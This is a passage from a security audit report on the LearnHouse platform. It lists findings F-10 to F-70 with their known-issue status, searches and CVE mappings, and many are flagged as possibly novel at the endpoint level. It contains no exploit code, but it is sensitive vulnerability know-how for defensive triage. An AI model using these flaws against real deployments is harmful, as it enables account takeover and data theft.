**Known-issue status**: Known/documented footgun — `/_next/image` with `remotePatterns` hostname `**` is the textbook image-optimizer SSRF/open-proxy ([wildcard remotePatterns → SSRF proxy](https://dev.to/anas_sheikh_2/a-wildcard-in-your-nextconfig-image-remotepatterns-might-turn-your-site-into-an-ssrf-proxy-3nc1), [Invicti: Next.js image blind SSRF](https://www.invicti.com/web-application-vulnerabilities/next-js-image-blind-ssrf), [GHSA-39gx-38xf-c348](https://github.com/makeplane/plane/security/advisories/GHSA-39gx-38xf-c348)). May also be LearnHouse [CVE-2025-12276](https://www.tenable.com/cve/CVE-2025-12276) ("Image Handler information disclosure"), though that CVE's detail is thin.

**F-11 — Collab: board VIEWERs get WRITE access**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse hocuspocus board viewer write readOnly`.

**F-12 — `POST /trail/start` trusts body `user_id` (BOLA write / mass assignment)**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse trail/start body user_id BOLA mass assignment`.

**F-13 — Admin API ignores the token's `rights` scopes**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse admin api token rights scope ignored`.

**F-14 — CORS reflects any origin with credentials in `tenancy=multi` (default regexp)**
**Known-issue status**: Known/documented footgun — Starlette/FastAPI CORS reflecting the request Origin with `allow_credentials=True` is a well-known misconfiguration ([GHSA-9jfm-9rc6-2hfq](https://osv.dev/vulnerability/GHSA-9jfm-9rc6-2hfq), [FastAPI CORS docs](https://fastapi.tiangolo.com/tutorial/cors/)). Multi-tenant-only here. Not LearnHouse-CVE'd.

**F-15 — Login timing user-enumeration**
**Known-issue status**: Known hardening item — timing-based user-enumeration is a recognized defense-in-depth class ([CWE-208](https://cwe.mitre.org/data/definitions/208.html)). Not LearnHouse-CVE'd.

**F-16 — Account lockout evaluated only on the correct-password path**
**Known-issue status**: Known hardening item — incomplete brute-force protection ([CWE-307](https://cwe.mitre.org/data/definitions/307.html)). Not LearnHouse-CVE'd.

**F-17 — No DB unique constraint on `User.email` (SELECT-then-INSERT TOCTOU)**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse user email unique constraint TOCTOU duplicate`. Race/[CWE-362](https://cwe.mitre.org/data/definitions/362.html) class; no LearnHouse advisory.

**F-18 — `/monitoring/feedback` unauthenticated, no rate limit → Sentry quota exhaustion**
**Known-issue status**: Known hardening item — missing rate limit on an unauth relay (quota-exhaustion/DoS class, [CWE-770](https://cwe.mitre.org/data/definitions/770.html)). Not LearnHouse-CVE'd.

**F-19 — CSRF origin-check middleware implemented but never registered (SameSite-mitigated)**
**Known-issue status**: Known hardening item — CSRF defense-in-depth; `SameSite=Lax; Secure` cookies are an accepted mitigation ([OWASP CSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)). Not LearnHouse-CVE'd.

**F-20 — Collab unbounded Yjs document/update size (storage-exhaustion DoS)**
**Known-issue status**: Known hardening item — allocation-without-limits DoS ([CWE-770](https://cwe.mitre.org/data/definitions/770.html)); authenticated. Not LearnHouse-CVE'd.

**F-21 — No edge security headers (HSTS/X-Frame-Options/CSP/Referrer-Policy)**
**Known-issue status**: Known hardening item — standard missing-secure-headers class ([OWASP Secure Headers Project](https://owasp.org/www-project-secure-headers/)). Not LearnHouse-CVE'd.

**F-22 — Collab per-IP rate limiter blind behind nginx (`COLLAB_TRUST_PROXY`)**
**Known-issue status**: Known hardening item — same real-IP-behind-reverse-proxy class as F-05 ([XFF/real-IP class](https://github.com/fastify/fastify/issues/5865)). Not LearnHouse-CVE'd.

**F-23 — nginx forwards internal/`ydoc` routes to the internet (defense-in-depth)**
**Known-issue status**: Known hardening item — internal-route edge exposure; keys fail-closed, so defense-in-depth only. **Note:** F-68 removes the "the key is secret" assumption for CLI-provisioned installs. Not separately CVE'd.

**F-24 — SMTP `Subject` not CR/LF-sanitized (email header injection)**
**Known-issue status**: Known hardening item — email header/CRLF injection is a known class ([CWE-93](https://cwe.mitre.org/data/definitions/93.html)); mitigated (Resend JSON API default). Not LearnHouse-CVE'd.

**F-25 — Import: `scorm/` subtree bypasses `IMPORTABLE_EXTENSIONS` allowlist**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse scorm import extension allowlist bypass`.

**F-26 — [AI-gated] Playground generator injects RAG content without course READ**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse playground generator RAG course read`. AI-gated.

**F-27 — [AI-gated] Activity AI-chat session history by client-supplied `aichat_uuid`**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse activity ai-chat session history uuid authorization`. AI-gated.

**F-28 — Draft (`published=False`) activities/assignments returned to course-readers**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse draft activity assignment disclosure`. Adjacent: LearnHouse [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270) (assignment IDOR class).

**F-29 — Comment content not run through `validate_rich_content` (latent stored XSS)**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse comment validate_rich_content stored xss`.

**F-30 — Collab `boardUuid` unvalidated before internal-API URL interpolation**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse collab boardUuid path interpolation internal api`.

**F-31 — OAuth `callbackUrl` not re-wrapped in `safeRedirectUrl`**
**Known-issue status**: Known hardening item — open-redirect defense-in-depth ([CWE-601](https://cwe.mitre.org/data/definitions/601.html)); multi-tenant-conditional. Not LearnHouse-CVE'd.

**F-32 — `org.scripts` = arbitrary JS injected as live `<script>` on every org page**
**Known-issue status**: Known design choice — an **intended** admin capability (a footgun, not a bug), in the same org-customization area as LearnHouse [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269) (org-settings preview XSS). Becomes a cross-boundary stored-XSS lever only when chained with F-01.

**F-33 — [AI-gated] Course-planning forwards attacker URLs to the LLM provider**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse course-planning attachment url llm provider ssrf`. Provider-side fetch, AI-gated.

**F-34 — Stored XSS via `javascript:` URIs at `href` sinks that skip `safeHref` (3 sinks)**
**Known-issue status**: Known class, partially patched — LearnHouse [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269) is a published XSS in the org settings/customization **preview** page, which plausibly matches this finding's **landing-customization sink (Sink 2)**; the **profile-link sink (Sink 1, any registered user)** is not separately advised and is **possibly novel**. `javascript:`-URI href XSS is a documented class.

**F-35 — Unauthenticated disclosure of the full organization config**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse public org config disclosure admin_toggles security`.

**F-36 — Cross-tenant/cross-cohort PRIVATE+DRAFT folder disclosure via `GET /folders/{uuid}` (IDOR)**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse folders/{uuid} private draft folder IDOR disclosure`. Adjacent: [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270) (IDOR), [CVE-2025-12276](https://www.tenable.com/cve/CVE-2025-12276) (info disclosure).

**F-37 — Zapier integration ignores the API token's `rights` → member-PII + exfil webhooks**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse zapier api token rights member PII exfil`.

**F-38 — Folder/library listings omit the `published` gate → draft leak**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse folder listing published gate draft course leak`.

**F-39 — `DELETE /orgs/{id}/users/all` has no last-admin guard (amplifies F-01)**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse DELETE orgs users/all last-admin guard maintainer`.

**F-40 — Custom-domain verification tokens & inventory readable by any org member**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse custom domain verification token member read`.

**F-41 — Unauthenticated invite-code lookup (`read` no-op)**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse unauthenticated invite code lookup`.

**F-42 — Password-reset code delivered in the URL query string (Referer/history leak)**
**Known-issue status**: Known hardening item — sensitive token in a URL/GET query string ([CWE-598](https://cwe.mitre.org/data/definitions/598.html)); mitigated (one-time, 1h TTL). Not LearnHouse-CVE'd.

**F-43 — Open redirect in `/redirect_from_auth` via attacker-set `LH_custom_domain` cookie**
**Known-issue status**: Known hardening item — open redirect ([CWE-601](https://cwe.mitre.org/data/definitions/601.html)); chain-dependent, multi-tenant-only. Not LearnHouse-CVE'd.

**F-44 — [integration] Judge0 code-exec: any authed user, no course binding + no size/rate limits**
**Known-issue status**: Known class, partially patched — the underlying risk (any authed user reaching a Judge0 sandbox) is exactly what the 2024 Judge0 sandbox-escape CVEs exploit ([CVE-2024-29021 SSRF→escape / GHSA-q7vg-26pg-v5hr](https://github.com/judge0/judge0/security/advisories/GHSA-q7vg-26pg-v5hr), [CVE-2024-28185/28189](https://thehackernews.com/2024/04/sandbox-escape-vulnerabilities-in.html)). The **LearnHouse-side** gap (no course-binding + no size/rate limits on `/code/execute*`) is **possibly novel**.

**F-45 — Public-board member roster (incl. email) leaks to anonymous/cross-org**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse public board members email disclosure`. Adjacent: [CVE-2025-12276](https://www.tenable.com/cve/CVE-2025-12276) (info disclosure).

**F-46 — Tinybird analytics `POST /analytics/events` poisoning by any member**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse analytics events tinybird dashboard poisoning`.

**F-47 — Podcasts toggle enforced on only 4/17 endpoints + 1 GB in-RAM audio-upload DoS**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse podcasts feature toggle episode upload DoS`.

**F-48 — [AI-gated] Boards/Playgrounds feature gates fail open on body-param AI routes**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse boards playgrounds feature gate fail open`. AI-gated.

**F-49 — [multi-tenant] Cross-tenant community create/read via broken RBAC element string**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse cross-tenant community create org_id RBAC element`. Multi-tenant.

**F-50 — Activity version-history endpoints bypass paywall + usergroup lock + draft gate**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse activity version history paywall lock draft bypass`. Adjacent: [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270).

**F-51 — `GET /chapters/{id}` returns draft activities with full content**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse chapters/{id} draft activity content disclosure`. Adjacent: [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270).

**F-52 — `PUT /users/{id}` lets a Maintainer change a co-member's email → ATO**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse PUT users/{id} maintainer email change takeover`.

**F-53 — `POST /usergroups/` grants any org member (missing `usergroups.action_create`)**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse POST usergroups any org member create BFLA`.

**F-54 — `PUT /courses/{uuid}`: a course CONTRIBUTOR can publish/unpublish**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse course update contributor publish unpublish`.

**F-55 — Cross-org usergroup lock: `_load_usergroup` resolves UUID globally**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse usergroup lock cross-org resolve`. Multi-tenant.

**F-56 — API tokens bypass their own `rights` on discussion moderation**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse api token discussion moderation rights bypass`.

**F-57 — Draft assignment-task content served by by-uuid task reads**
**Known-issue status**: Known class, partially patched — same **assignments** component as LearnHouse [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270) (submission `sub_file` IDOR); this is a **distinct sink** (draft task content), so possibly novel within a CVE'd component.

**F-58 — `update_user` persists unvalidated `details` + `avatar_image` (bypasses image-upload validation)**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse update_user avatar_image details unvalidated`. Adjacent: [CVE-2025-12268](https://www.cvedetails.com/cve/CVE-2025-12268/) (thumbnail upload — different sink).

**F-59 — `GET /discussions/{uuid}/reactions` returns every reactor's identity**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse discussion reactions reactor identity disclosure`.

**F-60 — Reaction `emoji` stored raw (spam + latent stored-XSS sink)**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse reaction emoji stored raw latent xss`.

**F-61 — Auth rate limiter non-atomic check-then-increment (race)**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse rate limiter non-atomic check-then-increment race`. Race/[CWE-362](https://cwe.mitre.org/data/definitions/362.html) class.

**F-62 — [SaaS] Usage/seat quota check not atomic with create (race)**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse usage seat quota check race TOCTOU`. [CWE-362](https://cwe.mitre.org/data/definitions/362.html); SaaS-only.

**F-63 — `UserOrganization` missing unique constraint → duplicate-membership race**
**Known-issue status**: No matching public advisory — **possibly novel**. Searched: `learnhouse UserOrganization unique constraint duplicate membership race`. [CWE-362](https://cwe.mitre.org/data/definitions/362.html).

**F-64 — CSV formula injection via signup-field label/key in the export header**
**Known-issue status**: Known class, partially patched — CSV/formula injection is a documented class ([OWASP CSV Injection](https://owasp.org/www-community/attacks/CSV_Injection)); LearnHouse already guards the export **data** cells with `_csv_safe` but **not** the **header** row — literally a partial patch. Not separately CVE'd.

**F-65 — [latent] Stored embed `embedUrl` → `<iframe src>` with no render-time scheme check**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse embed embedUrl iframe src scheme validation`. Adjacent: [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269) (LearnHouse XSS class).

**F-66 — Email-verification token bound to `user_uuid` but not the email (account pre-hijack)**
**Known-issue status**: Known class, partially patched — this is the GitLab [CVE-2023-7028](https://nvd.nist.gov/vuln/detail/CVE-2023-7028) class (verification/reset token not bound to the specific address → verify/own an email you don't control); the LearnHouse instance (uuid-bound token + dead `invalidate_verification_tokens`) is **possibly novel**.

**F-67 — verify-email auto-sign-in skips the org allowed-login-method policy**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse verify-email auto sign-in allowed login method policy`.

**F-68 — CLI setup writes a hardcoded constant `COLLAB_INTERNAL_KEY`**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse CLI COLLAB_INTERNAL_KEY hardcoded default secret`. Hardcoded/shared-secret *class* ([CWE-798](https://cwe.mitre.org/data/definitions/798.html), Grafana/Jenkins/SonarQube family); no LearnHouse advisory for this specific default.

**F-69 — Certificate-verification read performs no ownership/RBAC check**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse certificate verification endpoint no RBAC ownership`. (May be an intended public-verification page — flagged for the human.)

**F-70 — Additional unsanitized URL sinks in the Boards editor extensions**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse boards editor extension href iframe src xss`. Adjacent: [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269) (LearnHouse XSS class); same `safeHref`/scheme-gap family as F-34/F-65, distinct components.

---

## All 70 findings — known-issue status

| # | Finding | Status | Notes |
|---|---------|--------|-------|
| F-01 | Maintainer→Admin role-assignment privesc | ❓ No public match | Not among LearnHouse's 4 CVEs ([list](https://app.opencve.io/cve/?vendor=learnhouse)). **Possibly novel.** |
| F-02 | Admin-API email-swap ATO + `anonymize_user` | ❓ No public match | Email-swap-ATO class echoes [CVE-2023-7028](https://nvd.nist.gov/vuln/detail/CVE-2023-7028); this admin-API sink unadvised. **Possibly novel.** |
| F-03 | Markdown-activity stored XSS (`rehype-raw`) | ⚠️ Known class, partially patched | `rehype-raw` w/o `rehype-sanitize` = documented footgun ([CopilotKit #3938](https://github.com/CopilotKit/CopilotKit/issues/3938)); LearnHouse XSS [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269) is a different page. |
| F-04 | `/activities/id/{id}` paywall/lock/draft bypass | ❓ No exact public match | Adjacent LearnHouse IDOR [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270) (diff. sink). **Possibly novel.** |
| F-05 | XFF spoofing → rate-limit bypass | ⚠️ Known/documented footgun | nginx `$proxy_add_x_forwarded_for` + XFF[0] trust ([class](https://github.com/fastify/fastify/issues/5865)). |
| F-06 | Caption-code path traversal → file write | ❓ No public match | AI-gated. **Possibly novel.** |
| F-07 | RAG chat bypasses course-read authz | ❓ No public match | AI-gated. **Possibly novel.** |
| F-08 | Scenario-gen without course authz | ❓ No public match | AI-gated. **Possibly novel.** |
| F-09 | Unauth `revalidateTag` + wildcard CORS | ⚠️ Known/documented footgun | Next.js on-demand revalidation should require a secret ([docs](https://nextjs.org/docs/app/building-your-application/data-fetching/fetching-caching-and-revalidating)). |
| F-10 | `/_next/image` SSRF (`remotePatterns:**`) | ⚠️ Known/documented footgun | Textbook Next.js image SSRF ([DEV](https://dev.to/anas_sheikh_2/a-wildcard-in-your-nextconfig-image-remotepatterns-might-turn-your-site-into-an-ssrf-proxy-3nc1), [GHSA-39gx-38xf-c348](https://github.com/makeplane/plane/security/advisories/GHSA-39gx-38xf-c348)); maybe LearnHouse [CVE-2025-12276](https://www.tenable.com/cve/CVE-2025-12276). |
| F-11 | Collab board VIEWERs get WRITE | ❓ No public match | **Possibly novel.** |
| F-12 | `/trail/start` body `user_id` BOLA | ❓ No public match | **Possibly novel.** |
| F-13 | Admin API ignores token `rights` | ❓ No public match | **Possibly novel.** |
| F-14 | CORS reflect-origin + credentials (multi) | ⚠️ Known/documented footgun | Starlette/FastAPI CORS misconfig ([GHSA-9jfm-9rc6-2hfq](https://osv.dev/vulnerability/GHSA-9jfm-9rc6-2hfq)). |
| F-15 | Login timing user-enumeration | ⚠️ Known hardening item | [CWE-208](https://cwe.mitre.org/data/definitions/208.html). |
| F-16 | Lockout only on correct-password path | ⚠️ Known hardening item | Incomplete brute-force protection ([CWE-307](https://cwe.mitre.org/data/definitions/307.html)). |
| F-17 | No unique constraint on `User.email` | ❓ No matching public advisory | Race/[CWE-362](https://cwe.mitre.org/data/definitions/362.html). **Possibly novel.** |
| F-18 | `/monitoring/feedback` unauth, no limit | ⚠️ Known hardening item | Missing rate limit ([CWE-770](https://cwe.mitre.org/data/definitions/770.html)). |
| F-19 | CSRF middleware unregistered (SameSite) | ⚠️ Known hardening item | [OWASP CSRF](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html). |
| F-20 | Unbounded Yjs doc DoS | ⚠️ Known hardening item | [CWE-770](https://cwe.mitre.org/data/definitions/770.html). |
| F-21 | No edge security headers | ⚠️ Known hardening item | [OWASP Secure Headers](https://owasp.org/www-project-secure-headers/). |
| F-22 | Collab rate limiter blind behind nginx | ⚠️ Known hardening item | Same real-IP-behind-proxy class as F-05. |
| F-23 | nginx forwards internal/`ydoc` routes | ⚠️ Known hardening item | Defense-in-depth; F-68 removes the "key is secret" assumption. |
| F-24 | SMTP `Subject` CRLF injection | ⚠️ Known hardening item | [CWE-93](https://cwe.mitre.org/data/definitions/93.html); mitigated. |
| F-25 | SCORM extension allowlist bypass | ❓ No matching public advisory | **Possibly novel.** |
| F-26 | Playground-gen RAG w/o course READ | ❓ No public match | AI-gated. **Possibly novel.** |
| F-27 | AI-chat history by client uuid | ❓ No public match | AI-gated. **Possibly novel.** |
| F-28 | Draft activity/assignment disclosure | ❓ No exact public match | Adjacent [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270). **Possibly novel.** |
| F-29 | Comment content not sanitized | ❓ No public match | **Possibly novel.** |
| F-30 | Collab `boardUuid` path interpolation | ❓ No public match | **Possibly novel.** |
| F-31 | OAuth `callbackUrl` not re-wrapped | ⚠️ Known hardening item | Open redirect ([CWE-601](https://cwe.mitre.org/data/definitions/601.html)). |
| F-32 | `org.scripts` arbitrary JS | ⚠️ Known design choice | Intended admin capability; org-customization XSS area of [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269). |
| F-33 | Course-planning fwd URLs to LLM | ❓ No public match | AI-gated, provider-side. **Possibly novel.** |
| F-34 | `javascript:` href sinks skip `safeHref` | ⚠️ Known class, partially patched | Landing sink plausibly = LearnHouse [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269); profile sink (any user) **possibly novel**. |
| F-35 | Unauth full org-config disclosure | ❓ No matching public advisory | **Possibly novel.** |
| F-36 | `/folders/{uuid}` private/draft IDOR | ❓ No exact public match | Adjacent [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270)/[12276](https://www.tenable.com/cve/CVE-2025-12276). **Possibly novel.** |
| F-37 | Zapier ignores token `rights` | ❓ No public match | **Possibly novel.** |
| F-38 | Folder listing omits `published` gate | ❓ No matching public advisory | **Possibly novel.** |
| F-39 | `DELETE /orgs/{id}/users/all` no last-admin | ❓ No public match | **Possibly novel.** |
| F-40 | Custom-domain token readable by member | ❓ No public match | **Possibly novel.** |
| F-41 | Unauth invite-code lookup | ❓ No public match | **Possibly novel.** |
| F-42 | Reset code in URL query string | ⚠️ Known hardening item | [CWE-598](https://cwe.mitre.org/data/definitions/598.html); mitigated. |
| F-43 | Open redirect via `LH_custom_domain` | ⚠️ Known hardening item | [CWE-601](https://cwe.mitre.org/data/definitions/601.html); chain/multi-tenant. |
| F-44 | Judge0 code-exec, no binding/limits | ⚠️ Known class, partially patched | Judge0 sandbox-escape CVEs ([CVE-2024-29021 / GHSA-q7vg-26pg-v5hr](https://github.com/judge0/judge0/security/advisories/GHSA-q7vg-26pg-v5hr)); LH-side gap **possibly novel**. |
| F-45 | Public-board member email leak | ❓ No exact public match | Adjacent [CVE-2025-12276](https://www.tenable.com/cve/CVE-2025-12276). **Possibly novel.** |
| F-46 | Tinybird analytics event poisoning | ❓ No public match | **Possibly novel.** |
| F-47 | Podcasts toggle gap + 1GB upload DoS | ❓ No matching public advisory | **Possibly novel.** |
| F-48 | Boards/Playgrounds gate fail-open | ❓ No public match | AI-gated. **Possibly novel.** |
| F-49 | Cross-tenant community create (RBAC) | ❓ No matching public advisory | Multi-tenant. **Possibly novel.** |
| F-50 | Version-history paywall/lock/draft bypass | ❓ No exact public match | Adjacent [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270). **Possibly novel.** |
| F-51 | `/chapters/{id}` draft content leak | ❓ No exact public match | Adjacent [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270). **Possibly novel.** |
| F-52 | Maintainer email-swap ATO (`/users`) | ❓ No public match | **Possibly novel.** |
| F-53 | `POST /usergroups/` any member (BFLA) | ❓ No public match | **Possibly novel.** |
| F-54 | Contributor can publish/unpublish course | ❓ No public match | **Possibly novel.** |
| F-55 | Cross-org usergroup lock (global resolve) | ❓ No matching public advisory | Multi-tenant. **Possibly novel.** |
| F-56 | API token bypass rights on moderation | ❓ No public match | **Possibly novel.** |
| F-57 | Draft assignment-task content leak | ⚠️ Known class, partially patched | Same assignments component as LearnHouse [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270); distinct sink. |
| F-58 | `update_user` unvalidated `avatar_image`/`details` | ❓ No exact public match | Adjacent [CVE-2025-12268](https://www.cvedetails.com/cve/CVE-2025-12268/). **Possibly novel.** |
| F-59 | `/discussions/{uuid}/reactions` identity leak | ❓ No public match | **Possibly novel.** |
| F-60 | Reaction `emoji` stored raw | ❓ No public match | **Possibly novel.** |
| F-61 | Non-atomic rate limiter (race) | ❓ No matching public advisory | [CWE-362](https://cwe.mitre.org/data/definitions/362.html). **Possibly novel.** |
| F-62 | Non-atomic quota/seat check (race) | ❓ No matching public advisory | [CWE-362](https://cwe.mitre.org/data/definitions/362.html); SaaS. **Possibly novel.** |
| F-63 | `UserOrganization` no unique constraint | ❓ No matching public advisory | [CWE-362](https://cwe.mitre.org/data/definitions/362.html). **Possibly novel.** |
| F-64 | CSV injection in export **header** | ⚠️ Known class, partially patched | [OWASP CSV Injection](https://owasp.org/www-community/attacks/CSV_Injection); data cells guarded, header not. |
| F-65 | Embed `embedUrl` → iframe `src` (no scheme) | ❓ No exact public match | Adjacent [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269). **Possibly novel.** |
| F-66 | Email-verify token not email-bound | ⚠️ Known class, partially patched | GitLab [CVE-2023-7028](https://nvd.nist.gov/vuln/detail/CVE-2023-7028) class; LH instance **possibly novel**. |
| F-67 | verify-email skips login-method policy | ❓ No public match | **Possibly novel.** |
| F-68 | CLI hardcoded `COLLAB_INTERNAL_KEY` | ❓ No exact public match | Shared-secret class ([CWE-798](https://cwe.mitre.org/data/definitions/798.html)); no LH advisory. **Possibly novel.** |
| F-69 | Cert-verify read, no RBAC | ❓ No public match | May be intended public verification. **Possibly novel.** |
| F-70 | Boards editor URL sinks (href/iframe) | ❓ No exact public match | Adjacent [CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269). **Possibly novel.** |

**Totals:** 47 possibly novel · 23 known (documented class / footgun / design choice / hardening) · 0 already-hardened-by-vendor — 70 findings. Of the 23 known, 6 map to published CVEs (LearnHouse **CVE-2025-12269** → F-34/F-32/F-03-area; **CVE-2025-12270** → F-57 + adjacent to F-04/F-28/F-36/F-50/F-51; **CVE-2025-12276** → F-10 + adjacent to F-36/F-45; Judge0 **CVE-2024-28185/28189/29021** → F-44; GitLab **CVE-2023-7028** as the class exemplar → F-66). **LearnHouse CVE-2025-12268 (course-thumbnail unrestricted upload) has no corresponding finding in this report** — flagged for the human.

---

**Stage complete.**

